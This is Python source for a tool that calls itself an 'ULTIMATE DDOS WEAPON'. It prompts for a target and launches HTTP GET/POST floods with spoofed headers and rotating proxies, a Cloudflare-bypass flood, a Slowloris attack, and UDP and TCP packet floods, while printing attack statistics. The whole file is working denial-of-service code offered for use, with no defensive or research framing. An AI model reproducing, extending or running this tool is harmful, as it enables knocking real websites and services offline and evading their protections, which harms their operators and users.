import os
import sys
import time
import random
import socket
import threading
import requests
import ssl
import socks
from fake_useragent import UserAgent
from colorama import Fore, init
from concurrent.futures import ThreadPoolExecutor
import cloudscraper
import httpx
import asyncio

init(autoreset=True)

# ===== CONFIG =====
MAX_THREADS = 50000  # Max threads (adjust based on your system)
REQUEST_TIMEOUT = 10  # Timeout for requests
SLOWLORIS_DELAY = 15  # Delay for Slowloris attack
PROXY_TIMEOUT = 5  # Proxy timeout

# ===== COLORS =====
R = Fore.RED
G = Fore.GREEN
Y = Fore.YELLOW
C = Fore.CYAN
W = Fore.WHITE
M = Fore.MAGENTA

# ===== USER AGENTS =====
ua = UserAgent()

# ===== PROXY SUPPORT =====
proxies = []


def load_proxies(file="proxies.txt"):
    global proxies
    try:
        with open(file, "r") as f:
            proxies = [line.strip() for line in f if line.strip()]
        print(f"{G}[+] Loaded {len(proxies)} proxies")
    except:
        print(f"{R}[-] Proxy file not found. Running without proxies.")


# ===== ATTACK STATS =====
stats = {"requests": 0, "success": 0, "failed": 0, "start_time": time.time()}


# ===== RANDOMIZATION =====
def random_string(length=10):
    return "".join(
        random.choices(
            "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", k=length
        )
    )


def random_ip():
    return f"{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}.{random.randint(1, 255)}"


# ===== LAYER 7 ATTACKS =====
def http_flood(target, method="GET"):
    global stats
    while True:
        try:
            proxy = random.choice(proxies) if proxies else None
            headers = {
                "User-Agent": ua.random,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Connection": "keep-alive",
                "X-Forwarded-For": random_ip(),
                "Referer": f"https://www.google.com/?q={random_string(5)}",
            }

            payload = f"?{random_string(8)}={random_string(12)}"
            url = target + payload

            if method == "GET":
                if proxy:
                    proxies_dict = {
                        "http": f"http://{proxy}",
                        "https": f"http://{proxy}",
                    }
                    response = requests.get(
                        url,
                        headers=headers,
                        proxies=proxies_dict,
                        timeout=REQUEST_TIMEOUT,
                    )
                else:
                    response = requests.get(
                        url, headers=headers, timeout=REQUEST_TIMEOUT
                    )
            else:
                data = {random_string(5): random_string(10)}
                if proxy:
                    proxies_dict = {
                        "http": f"http://{proxy}",
                        "https": f"http://{proxy}",
                    }
                    response = requests.post(
                        url,
                        headers=headers,
                        data=data,
                        proxies=proxies_dict,
                        timeout=REQUEST_TIMEOUT,
                    )
                else:
                    response = requests.post(
                        url, headers=headers, data=data, timeout=REQUEST_TIMEOUT
                    )

            stats["requests"] += 1
            if response.status_code < 400:
                stats["success"] += 1
                print(f"{G}[HTTP {method}] {response.status_code} {url}")
            else:
                stats["failed"] += 1
                print(f"{Y}[HTTP {method}] {response.status_code} {url}")

        except Exception as e:
            stats["failed"] += 1
            print(f"{R}[HTTP ERROR] {str(e)}")


# ===== CLOUDFLARE BYPASS =====
def cloudflare_bypass(target):
    scraper = cloudscraper.create_scraper()
    while True:
        try:
            payload = f"?{random_string(8)}={random_string(12)}"
            url = target + payload
            headers = {
                "User-Agent": ua.random,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Connection": "keep-alive",
            }
            response = scraper.get(url, headers=headers, timeout=REQUEST_TIMEOUT)
            stats["requests"] += 1
            if response.status_code < 400:
                stats["success"] += 1
                print(f"{G}[CLOUDFLARE BYPASS] {response.status_code} {url}")
            else:
                stats["failed"] += 1
                print(f"{Y}[CLOUDFLARE BYPASS] {response.status_code} {url}")
        except Exception as e:
            stats["failed"] += 1
            print(f"{R}[CLOUDFLARE ERROR] {str(e)}")


# ===== LAYER 4 ATTACKS =====
def udp_flood(target, port):
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            data = random._urandom(1024)
            sock.sendto(data, (target, port))
            print(f"{M}[UDP FLOOD] Sent 1024 bytes to {target}:{port}")
        except Exception as e:
            print(f"{R}[UDP ERROR] {str(e)}")


def tcp_flood(target, port):
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(REQUEST_TIMEOUT)
            sock.connect((target, port))
            sock.send(random._urandom(1024))
            print(f"{M}[TCP FLOOD] Sent 1024 bytes to {target}:{port}")
            sock.close()
        except Exception as e:
            print(f"{R}[TCP ERROR] {str(e)}")


def slowloris(target, port=80):
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(REQUEST_TIMEOUT)
            sock.connect((target, port))
            sock.send(f"GET /?{random_string(5)} HTTP/1.1\r\n".encode("utf-8"))
            sock.send(f"Host: {target}\r\n".encode("utf-8"))
            sock.send(f"User-Agent: {ua.random}\r\n".encode("utf-8"))
            sock.send("Connection: keep-alive\r\n".encode("utf-8"))
            while True:
                sock.send(f"X-a: {random_string(5)}\r\n".encode("utf-8"))
                time.sleep(SLOWLORIS_DELAY)
                print(f"{M}[SLOWLORIS] Keeping connection alive to {target}:{port}")
        except Exception as e:
            print(f"{R}[SLOWLORIS ERROR] {str(e)}")


# ===== STATS DISPLAY =====
def show_stats():
    while True:
        time.sleep(5)
        elapsed = time.time() - stats["start_time"]
        req_per_sec = stats["requests"] / elapsed if elapsed > 0 else 0
        success_rate = (
            (stats["success"] / stats["requests"] * 100) if stats["requests"] > 0 else 0
        )
        print(f"\n{C}=== ATTACK STATS ===")
        print(
            f"{C}Elapsed: {elapsed:.2f}s | Requests: {stats['requests']} | Success: {stats['success']} | Failed: {stats['failed']}"
        )
        print(f"{C}Req/sec: {req_per_sec:.2f} | Success rate: {success_rate:.2f}%")
        print(f"{C}===================\n")


# ===== MAIN ATTACK =====
def main():
    os.system("cls" if os.name == "nt" else "clear")
    print(f"""{R}
  ██████╗░░█████╗░██████╗░░██████╗░███████╗
  ██╔══██╗██╔══██╗██╔══██╗██╔════╝░██╔════╝
  ██║░░██║██║░░██║██║░░██║██║░░██╗░█████╗░░
  ██║░░██║██║░░██║██║░░██║██║░░╚██╗██╔══╝░░
  ██████╔╝╚█████╔╝██████╔╝╚██████╔╝███████╗
  ╚═════╝░░╚════╝░╚═════╝░░╚═════╝░╚══════╝
  {Y}       ULTIMATE DDOS WEAPON v2.0
  {C}       [ Layer 7 + Layer 4 Attacks ]
  {R}       [ Cloudflare Bypass Included ]
    """)

    target = input(f"{Y}[?] Target URL (e.g., https://example.com): {W}").strip()
    if not target.startswith(("http://", "https://")):
        print(f"{R}[-] Invalid URL. Must start with http:// or https://")
        sys.exit()

    threads = int(input(f"{Y}[?] Threads (1-50000): {W}"))
    duration = int(input(f"{Y}[?] Attack duration (seconds, 0 for infinite): {W}"))
    use_proxies = input(f"{Y}[?] Use proxies? (y/n): {W}").lower() == "y"

    if use_proxies:
        load_proxies()

    # Start stats thread
    threading.Thread(target=show_stats, daemon=True).start()

    # Start Layer 7 attacks
    with ThreadPoolExecutor(max_workers=threads) as executor:
        for _ in range(threads // 4):
            executor.submit(http_flood, target, "GET")
            executor.submit(http_flood, target, "POST")
            executor.submit(cloudflare_bypass, target)
            executor.submit(slowloris, target.split("//")[-1].split("/")[0])

    # Start Layer 4 attacks (optional)
    layer4 = input(f"{Y}[?] Enable Layer 4 attacks? (UDP/TCP) (y/n): {W}").lower()
    if layer4 == "y":
        target_ip = socket.gethostbyname(target.split("//")[-1].split("/")[0])
        port = int(input(f"{Y}[?] Target port (e.g., 80, 443): {W}"))
        for _ in range(threads // 10):
            threading.Thread(
                target=udp_flood, args=(target_ip, port), daemon=True
            ).start()
            threading.Thread(
                target=tcp_flood, args=(target_ip, port), daemon=True
            ).start()

    # Keep attack running
    if duration > 0:
        time.sleep(duration)
    else:
        while True:
            time.sleep(1)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Y}[!] Attack stopped by user.")
        sys.exit()
